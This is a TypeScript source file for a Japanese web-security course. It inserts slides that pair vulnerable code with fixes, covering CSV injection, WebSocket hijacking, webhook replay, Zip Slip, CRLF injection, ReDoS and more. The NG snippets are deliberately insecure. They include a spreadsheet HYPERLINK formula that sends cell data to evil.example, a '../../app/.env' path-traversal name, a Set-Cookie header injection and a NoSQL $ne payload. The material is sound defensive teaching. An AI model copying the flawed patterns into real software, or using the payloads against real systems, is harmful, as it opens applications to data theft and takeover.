/**
 * 完全版スライドへの追補。PR Audit の全問が「教材の内容だけで」解けるよう、
 * 不足していた攻撃手法・防御策を該当モジュールへ差し込む（削る / 足す のみ。他は studySlidesFull の組み立てを維持）。
 * 1 スライドの箇条書きは 3〜4 行以内。詳細は note・コード比較へ。
 */
import { cmp, concept, flow, P } from "./studySlidesFull";
import type { StudySlide } from "./studyData";

interface Edit {
  /** タイトルに含まれる文字列で指定して、削除するスライド */
  drop?: string[];
  /** タイトルに含まれる文字列の直後へ挿入する（章見出しは直前のスライドを引き継ぐ） */
  add?: { after: string; slides: StudySlide[] }[];
}

const EXTRA: Record<string, Edit> = {
  /* ---------- s09 XSS・クライアント出力 ---------- */
  s09: {
    drop: ["攻撃 3：被害の広がり方"],
    add: [
      {
        after: "少し高度な NG 例：リンクと innerHTML",
        slides: [
          cmp(
            "出口はブラウザだけではない：CSV インジェクション",
            ["NG: 利用者の入力をそのまま CSV へ", 'const row = [u.displayName, u.memo].join(",");\n// memo = =HYPERLINK("https://evil.example/?"&A1,"詳細")', 1],
            [
              "OK: 先頭の記号を無効化して引用",
              'const safe = (v: string) => (/^[=+\\-@\\t\\r]/.test(v) ? "\'" + v : v).replace(/"/g, \'""\');\nconst row = [u.displayName, u.memo].map((v) => `"${safe(v)}"`).join(",");',
              1,
            ],
            "= + - @ で始まるセルは、表計算ソフトが「数式」として実行する。先頭に ' を付けて、ただの文字にする。",
            "【日本語訳】/^[=+\\-@\\t\\r]/ は「= + - @ タブ 改行 のどれかで始まる」という意味です。該当したら先頭に ' を足し、表計算ソフトが数式として解釈しないようにします。引用符で囲むだけでは数式は防げません（CWE-1236）。",
          ),
          cmp(
            "出口はブラウザだけではない：postMessage の送信元",
            [
              "NG: 送信元の確認が部分一致",
              'window.addEventListener("message", (e) => {\n  if (e.origin.includes("secverify")) applyTheme(e.data);\n});\n// https://secverify.evil.example も通る',
              2,
            ],
            [
              "OK: origin を完全一致 + 中身を検証",
              'const ALLOWED = new Set(["https://app.secverify.example"]);\nwindow.addEventListener("message", (e) => {\n  if (!ALLOWED.has(e.origin)) return;\n  const msg = ThemeMessage.safeParse(e.data);\n  if (msg.success) applyTheme(msg.data);\n});',
              3,
            ],
            "event.origin は「完全一致の許可リスト」で確認し、届いた中身も型で検証する。",
            "【日本語訳】includes は部分一致のため、似た名前の別ドメインが通ります。Set.has で完全一致にし、さらに Zod などで形を確かめてから使います（CWE-346）。",
          ),
        ],
      },
    ],
  },

  /* ---------- s10 CSRF ---------- */
  s10: {
    add: [
      {
        after: "実務の安全例：JSON のみ受け付ける",
        slides: [
          flow(
            "WebSocket の盲点：Origin を見ないと乗っ取られる（CSWSH）",
            "WebSocket の接続は CORS のプリフライトで守られない。サーバーが Origin を確認しないと、他サイトから「ログイン済みの本人」として接続できる。",
            [
              ["adm", "ログイン中の利用者", "client"],
              ["evil", "攻撃者のページ", "attacker"],
              ["ws", "WebSocket サーバー", "server"],
              ["chk", "Origin 許可リスト", "defense"],
            ],
            [
              ["adm", "evil", "攻撃者のページを開く"],
              ["evil", "ws", "new WebSocket(\"wss://app/ws\")", true],
              ["adm", "ws", "Cookie が自動で付いて接続される", true],
              ["ws", "evil", "Origin を見ずに承認 → 本人として操作できる", true],
              ["ws", "chk", "対策: Upgrade 時に Origin を確認し、不一致なら 403"],
            ],
            "WebSocket のハンドシェイクは単純な GET で、ブラウザは CORS のプリフライトを行いません。Cookie 認証の WebSocket は、Upgrade の時点で Origin を許可リストと照合し、できれば短命トークンも併用します（CWE-1385）。",
          ),
        ],
      },
    ],
  },

  /* ---------- s12 セッション・署名 ---------- */
  s12: {
    add: [
      {
        after: "コード比較：ログアウトとパスワード変更",
        slides: [
          cmp(
            "コード比較：Webhook の署名検証とリプレイ防止",
            [
              "NG: 本文だけの署名 + 通常の比較",
              'const sig = req.headers.get("x-signature");\nif (sig === hmacSha256(secret, rawBody)) {\n  await handlePayment(JSON.parse(rawBody));\n}',
              2,
            ],
            [
              "OK: 時刻込み・定数時間比較・重複排除",
              "const { t, v1 } = parseHeader(req); // t=送信時刻\nif (Math.abs(Date.now() / 1000 - t) > 300) return reject();\nconst expected = hmacSha256(secret, `${t}.${rawBody}`);\nif (!timingSafeEqual(v1, expected)) return reject();\nif (!(await markProcessed(event.id))) return ok(); // 再送は無視",
              2,
            ],
            "署名は「誰が送ったか」、時刻は「いつ送ったか」、イベント ID は「1 回だけ」を守る。3 つ揃えて初めて再送を防げる。",
            "【日本語訳】timingSafeEqual は「比較にかかる時間が、どこで食い違ったかによらず一定」の比較です。通常の === は食い違った位置で止まるため、時間差から署名を推測される恐れがあります。時刻を署名の対象に含めると、盗まれたリクエストを後から再送しても許容時間（例: 5 分）を過ぎて拒否できます（CWE-345 / CWE-294）。",
          ),
        ],
      },
    ],
  },

  /* ---------- s13 認証・暗号 ---------- */
  s13: {
    drop: ["攻撃 2：トークンを平文で保存してしまう"],
    add: [
      {
        after: "コード比較：トークンの作り方",
        slides: [
          cmp(
            "コード比較：アカウント列挙を防ぐ",
            [
              "NG: 存在の有無で応答が変わる",
              'const user = await db.user.findUnique({ where: { email } });\nif (!user) return json({ error: "登録されていません" }, 404);\nawait sendResetMail(user.email);\nreturn json({ message: "送信しました" }, 200);',
              2,
            ],
            [
              "OK: 常に同じ応答・同じ処理時間",
              'const user = await db.user.findUnique({ where: { email } });\nif (user) void queueResetMail(user.email); // 待たずに非同期\nreturn json({ message: "登録があればメールを送りました" }, 202);',
              3,
            ],
            "ステータス・文面・処理時間の 3 つを揃える。メール送信を待つかどうかでも、時間差から存在が分かる。",
            "【日本語訳】404 と 200 の違い、文面の違い、メール送信を待つ分の処理時間の違いは、どれも「そのメールアドレスは登録されている」というヒントになります。攻撃者は大量に試して、有効なアドレスの一覧を作れます（CWE-204）。",
          ),
          cmp(
            "コード比較：固定 IV から、ランダム Nonce + AEAD へ",
            [
              "NG: 全て 0 の IV を使い回す",
              'const IV = Buffer.alloc(16, 0);\nconst c = createCipheriv("aes-256-cbc", KEY, IV);\nreturn Buffer.concat([c.update(plain, "utf8"), c.final()]);',
              1,
            ],
            [
              "OK: 毎回ランダムな Nonce + 改ざん検知付き",
              'const nonce = randomBytes(12);\nconst c = createCipheriv("aes-256-gcm", KEY, nonce);\nconst enc = Buffer.concat([c.update(plain, "utf8"), c.final()]);\nreturn Buffer.concat([nonce, c.getAuthTag(), enc]); // 復号時に先頭から取り出す',
              1,
            ],
            "同じ鍵で IV / Nonce を使い回さない。保存時に暗号文へ添えれば、復号で困らない。GCM なら改ざんも検知できる。",
            "【日本語訳】固定の IV だと、同じ平文は常に同じ暗号文になり、DB を見た人が「同じ値のレコード」を見分けられます。GCM は暗号化と改ざん検知を同時に行う方式（AEAD）で、Nonce は鍵ごとに一意であれば、秘密にする必要はありません（CWE-329）。",
          ),
        ],
      },
    ],
  },

  /* ---------- s15 認可・DB ---------- */
  s15: {
    drop: ["なぜ「アプリ側のチェック」では足りないか", "コード比較：ビューと関数の権限"],
    add: [
      {
        after: "コード比較：update のポリシー",
        slides: [
          cmp(
            "コード比較：Mass Assignment（まとめて代入）",
            [
              "NG: リクエストの本文をそのまま更新へ",
              "const body = await req.json();\nawait db.user.update({ where: { id: session.userId }, data: { ...body } });\n// body に role: \"ADMIN\" を足すだけで昇格",
              2,
            ],
            [
              "OK: 更新してよい項目だけを取り出す",
              "const Patch = z.object({ displayName: z.string().max(50), bio: z.string().max(300) }).strict();\nconst data = Patch.parse(await req.json());\nawait db.user.update({ where: { id: session.userId }, data });",
              1,
            ],
            "「受け取った物を全部入れる」をやめ、許可した項目だけを明示的に取り出す。",
            "【日本語訳】...body はオブジェクトの中身を展開して全部渡す書き方です。strict() は「決めた項目以外が混ざっていたら失敗」にします。role や isAdmin のような権限の項目は、更新の入口に置かないのが原則です（CWE-915）。",
          ),
          cmp(
            "コード比較：GraphQL はフィールド単位で認可する",
            [
              "NG: 入口の user だけ守る",
              "User: {\n  apiKeys: (parent, _, ctx) =>\n    ctx.db.apiKey.findMany({ where: { userId: parent.id } }),\n},\n// user(id) は他人でも引ける → ネストの apiKeys も丸見え",
              2,
            ],
            [
              "OK: リゾルバごとに「本人か」を確認",
              "User: {\n  apiKeys: (parent, _, ctx) => {\n    if (ctx.user?.id !== parent.id) throw new ForbiddenError();\n    return ctx.db.apiKey.findMany({ where: { userId: parent.id } });\n  },\n},",
              2,
            ],
            "GraphQL は同じデータに複数の経路から届く。守るのは入口ではなく、データを返すリゾルバごと。",
            "【日本語訳】parent は「ひとつ上の階層で返したユーザー」です。入口で守っていても、別の経路でそのユーザーのフィールドが辿られます。各リゾルバで本人確認をするのが BOLA（オブジェクト単位の認可漏れ）の対策です（CWE-639）。",
          ),
          cmp(
            "コード比較：Middleware だけに頼らない（多層防御）",
            [
              "NG: 「middleware で守っているから不要」",
              "// middleware.ts で /api/internal/* を保護済み\nexport async function GET(req: NextRequest) {\n  return NextResponse.json(await db.user.findMany());\n}",
              1,
            ],
            [
              "OK: データ層でも毎回、認可を確認",
              "export async function GET(req: NextRequest) {\n  const session = await requireSession(req);\n  assertRole(session, \"ADMIN\");\n  return NextResponse.json(await dal.listUsers(session.orgId));\n}",
              2,
            ],
            "middleware は入口の 1 枚目。ルートとデータアクセス層でも、同じ確認を行う。",
            "【日本語訳】middleware は URL の一致に頼るため、バイパスのヘッダ（CVE-2025-29927 型）、内部呼び出し、設定ミス、将来の matcher 変更で効かなくなることがあります。DAL（データアクセス層）に認可を置けば、入口が破られても被害が広がりません（CWE-862）。",
          ),
        ],
      },
    ],
  },

  /* ---------- s17 インジェクション・ファイル処理 ---------- */
  s17: {
    drop: ["パスの安全な扱い方", "攻撃の流れ：ダウンロード機能の replace", "攻撃 3：圧縮ファイルの展開で、棚の外に書く"],
    add: [
      {
        after: "コード比較：外部コマンドの起動",
        slides: [
          cmp(
            "コード比較：ファイルアップロードの検証",
            [
              "NG: 拡張子と元の名前を信用",
              'if (!file.name.match(/\\.(png|jpg|svg)$/i)) return bad();\nawait writeFile(path.join(PUBLIC_DIR, file.name), buf);\n// svg に <script> / 名前に ../',
              2,
            ],
            [
              "OK: 中身で判定・UUID で保存・別オリジンで配信",
              'const type = await fileTypeFromBuffer(buf); // マジックバイト\nif (!["image/png", "image/jpeg"].includes(type?.mime ?? "")) return bad();\nconst name = crypto.randomUUID() + "." + type.ext;\nawait putObject(PRIVATE_BUCKET, name, buf); // 配信は assets.example（別オリジン）',
              1,
            ],
            "名前・拡張子・Content-Type は全て利用者の自己申告。中身で確かめ、名前はサーバーが決める。",
            "【日本語訳】マジックバイトは、ファイルの先頭に書かれた「種類の目印」です。SVG は中にスクリプトを書けるため、画像として許可しないか無害化します。保存名を UUID にするとパス操作を防げ、別オリジンで配信すれば、万一スクリプトが入っても本体の Cookie に触れません（CWE-434）。",
          ),
          concept(
            "「中身が解釈される」入力：SSTI・NoSQL・XXE",
            [
              "テンプレート：利用者の文字列を、テンプレートとして実行しない",
              "NoSQL：{ $ne: null } のような「演算子」を、値として受け取らない",
              "XML：外部実体（<!ENTITY>）の展開を無効にする",
            ],
            [
              P("SSTI", "ejs.render(userTemplate)", "テンプレートの式が、サーバー上で動く", "danger"),
              P("NoSQL", 'findOne({ email, token })  // token = {"$ne": null}', "型が文字列とは限らない → 常に一致", "danger"),
              P("XXE", "parseXml(xml, { noent: true })", "外部実体で、サーバー上のファイルや内部 URL を読まれる", "danger"),
              P("対策", "固定テンプレート + 値の埋め込み / typeof === \"string\" / noent: false, nonet: true", "入力は「値」にだけ使う", "safe"),
            ],
            "共通点は「入力が、データではなく命令として解釈される」こと。SSTI は固定のテンプレートへ値だけを渡し（CWE-1336）、NoSQL は Zod 等で文字列型に固定し（CWE-943）、XML は DTD・外部実体を無効にします（CWE-611）。",
          ),
          cmp(
            "コード比較：Zip Slip（展開先のすり抜け）",
            [
              "NG: エントリ名をそのまま結合",
              "for (const entry of zip.getEntries()) {\n  const dest = path.join(extractDir, entry.entryName);\n  await fs.writeFile(dest, entry.getData());\n}\n// entryName = ../../app/.env",
              2,
            ],
            [
              "OK: 解決後のパスを、展開先の内側に限定",
              "const root = path.resolve(extractDir);\nfor (const entry of zip.getEntries()) {\n  const dest = path.resolve(root, entry.entryName);\n  if (!dest.startsWith(root + path.sep)) throw new Error(\"ZIP_SLIP\");\n  await fs.writeFile(dest, entry.getData());\n}",
              4,
            ],
            "圧縮ファイルの中の名前も、利用者の入力。解決（resolve）した後の位置が、展開先の内側か確かめる。",
            "【日本語訳】../ を含む名前だと、展開先の外にファイルを書けます。path.resolve で「本当の場所」にしてから、展開先 + 区切り文字で始まるかを見ます。シンボリックリンクを含むアーカイブは、リンクの展開も拒否します（CWE-22 / CWE-59）。",
          ),
          cmp(
            "コード比較：eval / new Function をやめて、AST の許可リストへ",
            [
              "NG: 利用者の式をそのまま実行",
              'const fn = new Function("score", `return ${body.formula}`);\nreturn fn(body.score);\n// formula = process.exit(1) / require("child_process")...',
              1,
            ],
            [
              "OK: 構文木を検査し、許可した形だけ評価",
              'const expr = parseExpressionAt(formula, 0, { ecmaVersion: 2022 });\nif (expr.end !== formula.length) throw new Error("TRAILING");\nvalidate(expr); // Literal / score / 四則演算 / Math.min 等だけ許可（computed アクセスは拒否）\nreturn evaluate(expr, score); // 自前の評価器で計算',
              2,
            ],
            "「式を文字列で受け取って実行する」設計自体を避ける。必要なら、許可リスト方式の評価器を自作する。",
            "【日本語訳】AST は、式を木構造に分解したものです。許可する種類（数値・score・四則演算・Math.min など）だけを通し、それ以外を拒否します。式の後ろに別の文が連結されていないか（expr.end）と、obj[\"constructor\"] のようなブラケット記法も拒否します（CWE-95 / CWE-94）。",
          ),
        ],
      },
    ],
  },

  /* ---------- s19 HTTP ヘッダ・キャッシュ ---------- */
  s19: {
    drop: ["守りの 3 点セット：CORS・CSRF・ヘッダ"],
    add: [
      {
        after: "コード比較：全ページにヘッダを付ける",
        slides: [
          cmp(
            "コード比較：認証済みレスポンスをキャッシュさせない",
            [
              "NG: 共有キャッシュで保存されうる",
              '// 利用者ごとの JSON なのに…\nreturn new Response(JSON.stringify(me), {\n  headers: { "Cache-Control": "public, max-age=300, s-maxage=300" },\n});',
              3,
            ],
            [
              "OK: private + no-store、Cookie で内容が変わると宣言",
              'return new Response(JSON.stringify(me), {\n  headers: {\n    "Cache-Control": "private, no-store",\n    Vary: "Cookie",\n  },\n});',
              3,
            ],
            "利用者ごとに内容が違う応答は、共有キャッシュ（CDN・プロキシ）に保存させない。",
            "【日本語訳】public と s-maxage は、CDN などの共有キャッシュにも保存を許します。すると、別の利用者へ他人の応答が返る事故が起きます。private は「ブラウザだけ」、no-store は「保存しない」、Vary は「この条件で内容が変わる」という意味です（CWE-524）。",
          ),
          cmp(
            "コード比較：CRLF インジェクション（ヘッダの改行）",
            [
              "NG: 入力をそのままヘッダ値へ",
              'res.setHeader("Content-Disposition", `attachment; filename="${filename}"`);\n// filename = a.csv"\\r\\nSet-Cookie: sid=攻撃者の値',
              1,
            ],
            [
              "OK: 改行を拒否し、安全な名前に限定",
              'if (/[\\r\\n]/.test(filename)) return bad();\nconst safe = filename.replace(/[^\\w.\\-]/g, "_");\nres.setHeader("Content-Disposition", `attachment; filename="${safe}"`);',
              1,
            ],
            "ヘッダの値に利用者の入力を入れるなら、改行（CR / LF）を許さない。",
            "【日本語訳】\\r\\n はヘッダの区切りです。入力に含まれると、攻撃者が別のヘッダ（Set-Cookie など）や応答本文を差し込めます。今の Node.js は不正な値を拒否しますが、他の層（プロキシ・古いランタイム）でも通らないよう、入力側で止めます（CWE-113）。",
          ),
        ],
      },
    ],
  },

  /* ---------- s20 レート制限・DoS ---------- */
  s20: {
    drop: ["「同時」って、どれくらい？", "攻撃 2：在庫・残高の同時の引き出し"],
    add: [
      {
        after: "コード比較：レート制限",
        slides: [
          cmp(
            "コード比較：ReDoS（正規表現で CPU を止められる）",
            [
              "NG: 入れ子の繰り返し",
              'const domainValid = /^([a-zA-Z0-9]+\\.?)+$/.test(domain);\n// "aaaaaaaaaaaaaaaaaaaaaaaa!" で数秒〜数分固まる',
              1,
            ],
            [
              "OK: 長さを先に制限し、曖昧さのない形に",
              'if (domain.length > 253) return bad();\nconst labelOk = domain.split(".").every((l) => /^[a-zA-Z0-9-]{1,63}$/.test(l));',
              2,
            ],
            "入力の長さを先に絞り、(a+)+ のような入れ子の繰り返しは書かない。",
            "【日本語訳】( ... + )+ のように繰り返しの中で繰り返すと、一致しないときに試す組み合わせが指数的に増えます（破滅的バックトラッキング）。Node.js は単一スレッドなので、1 件の入力で全員の処理が止まります（CWE-1333）。",
          ),
          cmp(
            "コード比較：GraphQL の深さ・件数・バッチを制限する",
            [
              "NG: 制限のないクエリ",
              "const server = new ApolloServer({ typeDefs, resolvers });\n// { user { friends { friends { friends { ... } } } } } や\n// 1 リクエストに 1000 個のクエリ（バッチ）",
              1,
            ],
            [
              "OK: 深さ・複雑さ・バッチ数に上限",
              "const server = new ApolloServer({\n  typeDefs,\n  resolvers,\n  allowBatchedHttpRequests: false,\n  validationRules: [depthLimit(6), costLimit({ maximumCost: 1000 })],\n});",
              4,
            ],
            "1 回のリクエストで使える作業量に、上限を決める。回数だけでなく「重さ」も数える。",
            "【日本語訳】GraphQL は 1 回のリクエストで、深い入れ子や大量のバッチを要求できます。HTTP のリクエスト回数で制限しても、1 回が極端に重いと止まりません。深さ・コスト・件数で制限し、バッチは無効または少数にします（CWE-400 / CWE-770）。",
          ),
          cmp(
            "コード比較：プロキシのヘッダを信じない（レート制限のキー）",
            [
              "NG: 偽装できるヘッダをキーに",
              'const key = req.headers.get("x-forwarded-for")?.split(",")[0] ?? "unknown";\nconst { success } = await ratelimit.limit(key);\n// 毎回違う値を送れば、制限に当たらない',
              1,
            ],
            [
              "OK: 認証済み ID をキーに（IP は信頼できる経路のみ）",
              "const session = await requireSession(req);\nconst { success } = await ratelimit.limit(`user:${session.userId}`);\n// IP を使うなら、信頼済みプロキシが上書きした値だけ",
              2,
            ],
            "クライアントが書き換えられる値は、制限の鍵にしない。鍵は「サーバーが知っている ID」を使う。",
            "【日本語訳】X-Forwarded-For は、信頼できるプロキシが上書きしない限り、クライアントが自由に書ける値です。ログイン前のエンドポイントでは、アカウント名・端末など複数の鍵を組み合わせ、信頼境界（どこまでが自分の管理下か）を決めて使います（CWE-307 / CWE-348）。",
          ),
        ],
      },
    ],
  },
};

export function applyExtras(id: string, slides: StudySlide[] | undefined): StudySlide[] | undefined {
  const edit = EXTRA[id];
  if (!slides || !edit) return slides;
  let out = slides.filter((s) => !(edit.drop ?? []).some((d) => "title" in s && s.title.includes(d)));
  for (const a of edit.add ?? []) {
    const i = out.findIndex((s) => "title" in s && s.title.includes(a.after));
    if (i < 0) throw new Error(`extras: anchor not found in ${id}: ${a.after}`);
    const section = out[i].section;
    out = [...out.slice(0, i + 1), ...a.slides.map((s) => ({ ...s, section }) as StudySlide), ...out.slice(i + 1)];
  }
  return out;
}
